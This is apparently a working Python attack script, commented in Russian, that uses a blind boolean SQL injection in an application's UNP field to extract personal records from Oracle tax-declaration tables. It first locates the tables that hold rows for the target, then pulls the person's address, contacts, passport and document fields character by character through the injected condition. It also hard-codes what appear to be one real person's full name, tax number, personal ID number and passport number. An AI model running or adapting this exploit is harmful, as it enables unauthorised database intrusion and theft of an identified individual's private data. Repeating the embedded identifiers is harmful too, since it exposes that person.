"""Данные декларации по субъекту: адрес, контакты, паспорт, документы.

Канал — тот же слепой оракул F-14 (1 бит на ответ), инъекция в слот УНП:
приложение строит `WHERE UNP='<unp>'`, значение подставляется без экранирования.
Якорная форма `<unp>'AND(<условие>)--` сохраняет индексный доступ приложения,
поэтому подзапросы к таблицам декларации идут по индексу.

Корреляция с таблицами декларации — литеральными ключами субъекта:
  * `CLN='<идентификационный номер>'` — работает всегда (Oracle затеняет
    внешнюю колонку `CLN` внутренней, условие `T.CLN=CLN` всегда истинно);
  * `CUNPF='<УНП>'` — по числовому УНП;
  * `UNP='<УНП>'` — для таблиц, у которых есть колонка UNP.
Условие `UNP=UNP` внутри таблицы всегда истинно и даёт ложные попадания,
поэтому литерал обязателен.

    python3 person_decl.py --unp <УНП> --fio <ФИО> --cln <CLN> [--pasp <PASP>]
                           [--budget 900] [--out <файл>]
"""
import json
import os
import sys
import time
from concurrent.futures import ThreadPoolExecutor

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import person_all as pa  # noqa: E402

ROOT = os.path.abspath(os.path.join(os.path.dirname(os.path.abspath(__file__)),
                                    '..', '..'))
SCHEMA = os.path.join(ROOT, 'data', 'grp', 'schema_columns.json')

UNP = 'CE6189161'
FIO = 'Мистечко Владислав Павлович'
CLN = '7082073A002PB7'
PASP = 'BY0996772'
OUTPATH = os.path.join(ROOT, 'data', 'grp', 'person_decl.json')
LOGPATH = os.path.join(ROOT, 'data', 'grp', 'person_decl.log')

# Таблицы декларации: список (таблица, [ключи]) — ключи проверяются по очереди.
CANDIDATES = [
    ('TNS04001', ['CLN=\'%s\'' % CLN, 'CUNPF=\'%s\'' % UNP]),
    ('TNS04004', ['CLN=\'%s\'' % CLN, 'CUNPF=\'%s\'' % UNP]),
    ('NRZ04001', ['CLN=\'%s\'' % CLN, 'CUNPF=\'%s\'' % UNP]),
    ('NRZ04004', ['CLN=\'%s\'' % CLN, 'CUNPF=\'%s\'' % UNP]),
    ('MNS04001', ['CLN=\'%s\'' % CLN, 'CUNPF=\'%s\'' % UNP]),
    ('WNS04001', ['CLN=\'%s\'' % CLN, 'CUNPF=\'%s\'' % UNP]),
    ('TNS04005', ['CLN=\'%s\'' % CLN, 'CUNPF=\'%s\'' % UNP]),
    ('TNS04006', ['CLN=\'%s\'' % CLN, 'CUNPF=\'%s\'' % UNP]),
    ('TNS04007', ['CLN=\'%s\'' % CLN, 'CUNPF=\'%s\'' % UNP]),
    ('TNS04011', ['CLN=\'%s\'' % CLN, 'CUNPF=\'%s\'' % UNP]),
    ('REESTRFL_REM', ['UNN=\'%s\'' % UNP, 'PASNUM=\'%s\'' % PASP,
                      'GNI=\'%s\'' % PASP, 'PASLNUM=\'%s\'' % PASP,
                      'PASNUM=\'%s\'' % PASP[2:], 'GNIP=\'%s\'' % PASP[2:],
                      'UNN=\'%s\'' % PASP]),
    ('DECLARATION', ['UNP=\'%s\'' % UNP]),
    ('DECLARATION_SAVE', ['UNP=\'%s\'' % UNP]),
    ('DECLARATION_SAVE2018', ['UNP=\'%s\'' % UNP]),
]

# Колонки, которые читаются первыми: адрес, контакты, паспорт, документы.
PRIORITY = [
    'VPADRES', 'VADRES', 'VKONTAKT', 'VPASSINF', 'XMLADR', 'XMLPASP',
    'VNAIMP', 'VNAIMF', 'VNAIMK', 'DREG', 'DOP', 'DROZHD', 'DREGR',
    'NDOK', 'NCOP', 'NOP', 'CSTATUS', 'VD', 'VUSER', 'VPRIM', 'VNOMREG',
    'VUNP', 'CUNP', 'CUNPF', 'CLN', 'DATAZ', 'SOATO', 'NDEL', 'NEXPORT',
    # внешний реестр
    'FAM', 'IMIA', 'OTCH', 'CITY', 'RAION', 'SOVET', 'OBL', 'KULICA',
    'ULICA', 'DOM', 'KORPUS', 'KVARTIRA', 'TEL', 'GNIP', 'PASNUM', 'PASLNUM',
    'PASKEMV', 'PASDATEV', 'PASDATER', 'STATUS', 'VIDDOK', 'MIND', 'TIP',
    'KGRAJ', 'KVID', 'GNI', 'DATAP', 'MAKET', 'DATAV', 'DATAPU', 'DATAVI',
    'TIPI', 'KPU', 'WGNI', 'DATAL', 'TIPIP', 'KUL', 'DATAVMNS', 'DATASPL',
]

DEADLINE = [None]


def log(msg):
    line = '%s  %s' % (time.strftime('%H:%M:%S'), msg)
    with open(LOGPATH, 'a', encoding='utf-8') as fh:
        fh.write(line + '\n')
    print(line, flush=True)


def out_of_time():
    return DEADLINE[0] is not None and time.time() > DEADLINE[0]


def probe(cond):
    """Истина/ложь по условию; None — запрос не разобран приложением."""
    try:
        return pa.oracle(cond, 'anchor')
    except Exception as exc:
        log('  ! %s: %s' % (cond[:60], str(exc)[:70]))
        return None


def count_rows(table, key, hi=10000):
    """Число строк по ключу: двоичный поиск по счётчику (BETWEEN)."""
    expr = '(SELECT COUNT(*) FROM %s WHERE %s)' % (table, key)
    if not probe('%sBETWEEN 1 AND %d' % (expr, hi)):
        return 0
    lo, high = 1, hi
    while lo < high:
        mid = (lo + high + 1) // 2
        if probe('%sBETWEEN 1 AND %d' % (expr, mid)):
            lo = mid
        else:
            high = mid - 1
    return lo


def main():
    global UNP, FIO, CLN, PASP, OUTPATH, LOGPATH
    budget = 900.0
    only = None
    for i, arg in enumerate(sys.argv):
        if arg == '--unp' and i + 1 < len(sys.argv):
            UNP = pa.UNP = sys.argv[i + 1]
        elif arg == '--fio' and i + 1 < len(sys.argv):
            FIO = pa.FIO = sys.argv[i + 1]
        elif arg == '--cln' and i + 1 < len(sys.argv):
            CLN = pa.CLN = sys.argv[i + 1]
        elif arg == '--pasp' and i + 1 < len(sys.argv):
            PASP = sys.argv[i + 1]
        elif arg == '--budget' and i + 1 < len(sys.argv):
            budget = float(sys.argv[i + 1])
        elif arg == '--only' and i + 1 < len(sys.argv):
            only = sys.argv[i + 1]
        elif arg == '--out' and i + 1 < len(sys.argv):
            OUTPATH = sys.argv[i + 1]
            LOGPATH = os.path.splitext(OUTPATH)[0] + '.log'

    started = time.time()
    DEADLINE[0] = started + budget
    open(LOGPATH, 'w').close()
    log('субъект: %s  УНП=%s  CLN=%s  PASP=%s' % (FIO, UNP, CLN, PASP))

    schema = json.load(open(SCHEMA, encoding='utf-8'))
    pool = ThreadPoolExecutor(max_workers=16)

    # --- фаза 1: в каких таблицах есть строки субъекта --------------------
    log('фаза 1: поиск строк субъекта…')
    found = []
    for table, keys in CANDIDATES:
        if only and table != only:
            continue
        if out_of_time():
            break
        for key in keys:
            if out_of_time():
                break
            cond = 'EXISTS(SELECT 1 FROM %s WHERE %s)' % (table, key)
            ok = probe(cond)
            if ok is None:
                continue
            if not ok:
                log('  %-18s %-28s нет' % (table, key))
                continue
            single = None
            count = count_rows(table, key)
            single = (count == 1) if count is not None else None
            log('  %-18s %-28s ЕСТЬ (строк: %s)'
                % (table, key, count if count is not None else '?'))
            found.append({'table': table, 'key': key, 'single': single,
                          'count': count})
            break

    # --- фаза 2: чтение полей --------------------------------------------
    result = {'unp': UNP, 'fio': FIO, 'cln': CLN, 'pasp': PASP,
              'generatedAt': time.strftime('%Y-%m-%dT%H:%M:%SZ', time.gmtime()),
              'sources': []}
    for source in found:
        table, key = source['table'], source['key']
        cols = schema.get(table, {}).get('identifiers', [])
        order = [c for c in PRIORITY if c in cols]
        order += [c for c in cols if c not in order]
        usable = []
        for col in order:
            # MIN над множеством строк даёт определённое значение и там, где
            # строк несколько: без агрегата скалярный подзапрос даёт ORA-01427
            # и все поля читаются пустыми.
            expr = '(SELECT MIN(%s) FROM %s WHERE %s)' % (col, table, key)
            # Якорная форма требует места: выражение с длинным литералом
            # CLN в неё не помещается, и длина молча читается как нулевая.
            # Форма OR короче на 9 байт и всегда укладывается в лимит поля.
            mode, form = pa.pick_mode(expr)
            if mode is None or not pa.fits(
                    'ASCII(SUBSTR(%s,1))BETWEEN 1 AND 255' % expr, 'or'):
                mode = 'or'
            if pa.fits('ASCII(SUBSTR(%s,1))BETWEEN 1 AND 255' % expr, mode):
                usable.append((col, expr, mode))
            elif pa.fits('ASCII(SUBSTR(%s,1))=32' % expr, mode):
                usable.append((col, expr, mode))
        log('фаза 2: %s — читаем %d из %d колонок' % (table, len(usable), len(cols)))
        entry = {'table': table, 'key': key, 'fields': {}}
        for col, expr, mode in usable:
            if out_of_time():
                entry['fields'][col] = '<время вышло>'
                continue
            value = pa.read_value(expr, pool, mode)
            entry['fields'][col] = value
            log('  %-18s %r' % (col, value))
        result['sources'].append(entry)

    result['requests'] = pa.STATS['requests']
    result['seconds'] = round(time.time() - started, 1)
    with open(OUTPATH, 'w', encoding='utf-8') as fh:
        json.dump(result, fh, ensure_ascii=False, indent=1)
    log('запросов: %d  время: %.1f s  записано: %s'
        % (pa.STATS['requests'], result['seconds'], OUTPATH))
    pool.shutdown(wait=False, cancel_futures=True)


if __name__ == '__main__':
    main()
